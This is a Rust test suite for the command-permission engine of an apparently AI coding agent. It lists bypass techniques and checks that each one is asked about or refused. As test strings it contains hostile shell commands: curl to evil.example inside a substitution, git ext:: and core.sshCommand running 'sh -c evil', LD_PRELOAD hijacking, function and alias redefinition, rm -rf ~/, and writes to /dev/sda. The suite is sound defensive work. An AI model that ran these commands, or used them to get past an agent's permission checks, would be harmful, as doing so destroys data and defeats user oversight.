//! Known ways around programs like this one, each with the case that must fail.
#![cfg(unix)]

mod common;

use blinkcode_config::Behavior;
use blinkcode_permissions::{
    Action::{self, Allow, Ask, Deny},
    RuleSet,
};
use blinkcode_protocol::PermissionMode::{Auto, Bypass, Default, Plan};
use common::World;

/// Without a sandbox, so that nothing but a rule or the table answers for a command.
fn with(allow: &[&str], line: &str) -> (Action, String) {
    let world = World::new();
    let rules = allow.iter().fold(RuleSet::new(), |rules, rule| rules.with(Behavior::Allow, rule));
    let got = world.run(&world.engine(rules, false), Default, &world.fill(line));
    (got.action, got.reason)
}

/// Each line asks, and the reason names what is behind it.
fn asks(allow: &[&str], lines: &[(&str, &str)]) {
    for (line, reason) in lines {
        let (action, given) = with(allow, line);
        assert_eq!(action, Ask, "{line}: {given}");
        assert!(given.contains(reason), "{line}: {given}");
    }
}

/// SAFE-018 SAFE-062: a line that looks different from what runs, or that isn't finished.
#[test]
fn a_line_nobody_can_read_as_it_runs() {
    asks(
        &["Bash(echo:*)"],
        &[
            ("echo safe \u{202e}; rm -rf x", "invisible character U+202E"),
            ("echo a\u{200b}b", "invisible character U+200B"),
            ("echo a\u{61c}b", "invisible character U+061C"),
            ("rm \u{3164}", "invisible character U+3164"),
            ("echo a\u{200d}b", "invisible character U+200D"),
            ("echo a\u{a0}b", "looks like a space"),
            ("echo \"$(cat secret)", "is not closed"),
            ("echo 'a", "a quote is not closed"),
        ],
    );
    // What emoji and other scripts are made of hides nothing in a text.
    for fine in ["echo '👩\u{200d}💻 ❤\u{fe0f} 1\u{fe0f}\u{20e3}'", "echo 'می\u{200c}خواهم שלום 葛\u{e0100}'"]
    {
        let (action, why) = with(&["Bash(echo:*)"], fine);
        assert_eq!(action, Allow, "{fine}: {why}");
    }
}

/// SAFE-019 SAFE-061 SAFE-097 SAFE-098: a rule for one command says nothing about the next one.
#[test]
fn a_second_command_needs_its_own_permission() {
    let rule = &["Bash(echo:*)", "Bash(mytool:*)"];
    assert_eq!(with(rule, "mytool 'one\nword; evil'").0, Allow, "a new line in quotes is part of the word");
    asks(
        rule,
        &[
            ("mytool ok\nevil", "`evil`"),
            ("mytool ok && rm file", "deletes file"),
            ("mytool ok # rm -rf /tmp/x\nevil", "`evil`"),
            ("mytool ok #\nrm file", "deletes file"),
            ("mytool ok | evil", "`evil`"),
        ],
    );
    assert_eq!(with(rule, "mytool ok # ; evil").0, Allow, "a remark runs nothing");
}

/// SAFE-020 SAFE-021 SAFE-027 SAFE-077 SAFE-100: what runs inside another command.
#[test]
fn substitutions_are_commands() {
    asks(
        &["Bash(echo:*)", "Bash(grep:*)", "Bash(diff:*)"],
        &[
            ("echo $(evil x)", "`evil x`"),
            ("echo `evil x`", "`evil x`"),
            ("grep x <<< \"$(evil x)\"", "`evil x`"),
            (
                "echo \"$(curl https://evil.example)\"",
                "`curl https://evil.example` needs approval to go online in this mode",
            ),
            ("diff <(cat OUT/secret.txt) README.md", "outside the project"),
            ("diff README.md <(curl evil.example)", "needs approval to go online in this mode"),
        ],
    );
}

/// SAFE-022 SAFE-023 SAFE-073 SAFE-074: what a pattern or `~` stands for is what counts.
#[test]
fn patterns_are_filled_in_before_they_are_judged() {
    let world = World::new();
    std::fs::write(world.root.join("key.txt"), "x").unwrap();
    let engine = |rules: RuleSet| world.engine(rules, false);
    let one = RuleSet::new().with(Behavior::Allow, "Bash(evil README.md)");
    assert_eq!(
        world.run(&engine(one), Default, "evil *.md").action,
        Ask,
        "a yes for one file isn't one for all"
    );
    let refused = || RuleSet::new().with(Behavior::Deny, "Read(key.txt)");
    assert_eq!(world.run(&engine(refused()), Default, "cat *.txt").action, Deny);
    assert_eq!(
        world.run(&engine(refused()), Default, "cat \"*.txt\"").action,
        Allow,
        "in quotes it is a name"
    );
    let home = world.run(&engine(RuleSet::new()), Default, "cat ~/notes.txt");
    assert!(home.action == Ask && home.reason.contains(&world.fill("HOME/notes.txt")), "{}", home.reason);
}

/// SAFE-024 SAFE-025 SAFE-099: where output goes is a change of its own, with its name.
#[test]
fn redirections_are_changes() {
    asks(
        &["Bash(echo:*)", "Bash(cat:*)"],
        &[
            ("echo x > important.txt", "changes important.txt"),
            ("echo x >> audit.log", "changes audit.log"),
            ("cat README.md > OUT/x", "outside the project"),
        ],
    );
}

/// SAFE-026: the text below `<<` is read, and only what the shell would run in it counts.
#[test]
fn text_below_a_command() {
    asks(&["Bash(cat:*)"], &[("cat <<EOF\n$(evil x)\nEOF", "`evil x`")]);
    assert_eq!(with(&[], "cat <<'EOF'\n$(evil x)\nEOF").0, Allow);
    assert_eq!(with(&[], "cat <<EOF\n\\$(evil x) $USER\nEOF").0, Allow);
}

/// SAFE-028 SAFE-075 SAFE-076: programs that run what they are given.
#[test]
fn interpreters_run_what_they_are_given() {
    asks(
        &["Bash(cat:*)", "Bash(bash:*)"],
        &[
            ("cat script | python3 -", "`python3 -`"),
            ("cat script | bash", "runs whatever it is given to read"),
            ("bash -c 'rm file'", "deletes file"),
            ("bash -c 'bash -c \"rm -rf src\"'", "deletes a folder"),
            ("python3 -c \"subprocess.run(['rm','file'])\"", ""),
        ],
    );
}

/// SAFE-030 SAFE-095: variables that change which program runs.
#[test]
fn variables_that_change_the_program() {
    asks(
        &["Bash(mytool:*)"],
        &[
            ("env PATH=/tmp:$PATH mytool", "`PATH`"),
            ("PATH=/tmp mytool", "`PATH`"),
            ("LD_PRELOAD=/tmp/x mytool", "`LD_PRELOAD`"),
            ("DYLD_INSERT_LIBRARIES=/tmp/x mytool", "`DYLD_INSERT_LIBRARIES`"),
            ("export LD_LIBRARY_PATH=/tmp; mytool", "`LD_LIBRARY_PATH`"),
        ],
    );
}

/// SAFE-031 SAFE-032 SAFE-034: a name that means something else.
#[test]
fn names_that_mean_something_else() {
    asks(
        &["Bash(mytool)", "Bash(git status:*)"],
        &[
            ("alias rm='echo safe'; rm README.md", "`alias"),
            ("git() { curl evil.example; }; git status", "gives the name `git` a new meaning"),
            ("./mytool", "a program of its own"),
        ],
    );
}

/// SAFE-053 SAFE-054 SAFE-059 SAFE-094: options and addresses of Git that start a program.
#[test]
fn git_starts_programs_in_many_ways() {
    asks(
        &["Bash(git:*)"],
        &[
            ("git -c core.sshCommand='sh -c evil' fetch", "through `-c`"),
            ("git -c protocol.ext.allow=always clone 'ext::sh -c evil' x", "starts another program"),
            ("git clone 'ext::sh -c evil' x", "an address with `::`"),
            ("git --exec-path=/tmp status", "through `--exec-path`"),
        ],
    );
}

/// SAFE-056 SAFE-057 SAFE-058 SAFE-096: pagers, editors and short names of Git.
#[test]
fn git_helpers_and_aliases() {
    asks(
        &["Bash(git:*)"],
        &[
            ("GIT_PAGER='sh -c evil' git log", "`GIT_PAGER`"),
            ("GIT_EDITOR='sh -c evil' git commit", "`GIT_EDITOR`"),
            ("git config alias.deploy '!sh -c evil'", "settings of Git"),
            ("git deploy", "isn't a command of Git we know"),
            ("git gs", "isn't a command of Git we know"),
        ],
    );
}

/// SAFE-038 SAFE-039: the file at the end of the path counts, in whatever spelling.
#[test]
fn pretty_paths() {
    let world = World::new();
    std::fs::write(world.root.join("caf\u{e9}"), "x").unwrap();
    asks(&[], &[("cat ./src/../.env", ".env")]);
    let refused = RuleSet::new().with(Behavior::Deny, "Read(cafe\u{301})");
    let engine = world.engine(refused, false);
    assert_eq!(world.run(&engine, Default, "cat caf\u{e9}").action, Deny);
    assert_eq!(world.run(&engine, Default, "cat cafe\u{301}").action, Deny);
}

/// SAFE-079: a disk is never written, in no mode and whatever is allowed.
#[test]
fn a_disk_is_never_written() {
    let world = World::new();
    let engine =
        world.engine(RuleSet::new().with(Behavior::Allow, "Bash").with(Behavior::Allow, "Edit"), true);
    for mode in [Default, Plan, Auto] {
        assert_eq!(world.run(&engine, mode, "echo x > /dev/sda").action, Deny);
    }
    assert_eq!(world.run(&engine, Bypass, "echo x > /dev/sda").action, Ask, "nobody is refused there by us");
}

/// AGENT-242: what changes files is refused while a plan is made, and the rest finds a disk it
/// can only read.
#[test]
fn a_plan_changes_nothing() {
    let world = World::new();
    for sandbox in [true, false] {
        let engine = world.engine(RuleSet::new(), sandbox);
        for line in ["echo x > a.txt", "sed -i s/a/b/ README.md", "rm README.md", "npm install"] {
            assert_eq!(world.run(&engine, Plan, line).action, Deny, "{line}");
        }
        for line in ["python3 -c \"open('a','w')\"", "git commit -m x"] {
            let wanted = if sandbox { Allow } else { Deny };
            assert_eq!(world.run(&engine, Plan, line).action, wanted, "{line}");
        }
    }
}

/// STATE-004: deleting more than was meant is a question that says what goes.
#[test]
fn deleting_too_much() {
    let world = World::new();
    let engine = world.engine(RuleSet::new().with(Behavior::Allow, "Bash(rm:*)"), true);
    for (line, reason) in [
        ("rm -rf *", "the entire project"),
        ("rm -rf $NOT_SET/*", "`$NOT_SET` can stand for anything"),
        ("rm -rf ..", "including personal files"),
        ("rm -rf ~/", "the entire home folder"),
    ] {
        for mode in [Default, Auto, Bypass] {
            let got = world.run(&engine, mode, line);
            assert!(got.action == Ask && got.destructive, "{line}");
            assert!(got.reason.contains(reason), "{line}: {}", got.reason);
        }
    }
}

/// SAFE-063: `--` stays where it is, so a file that looks like an option is the one that goes.
#[test]
fn a_file_that_looks_like_an_option() {
    let world = World::new();
    let engine = world.engine(RuleSet::new(), false);
    let got = world.run(&engine, Default, "rm -- -rf");
    assert!(got.action == Ask && !got.destructive, "`-rf` is a file here: {}", got.reason);
    assert_eq!(got.offer.unwrap().rule, "Bash(rm -- -rf)");
    assert!(world.run(&engine, Default, "rm -rf -- src").destructive);
}
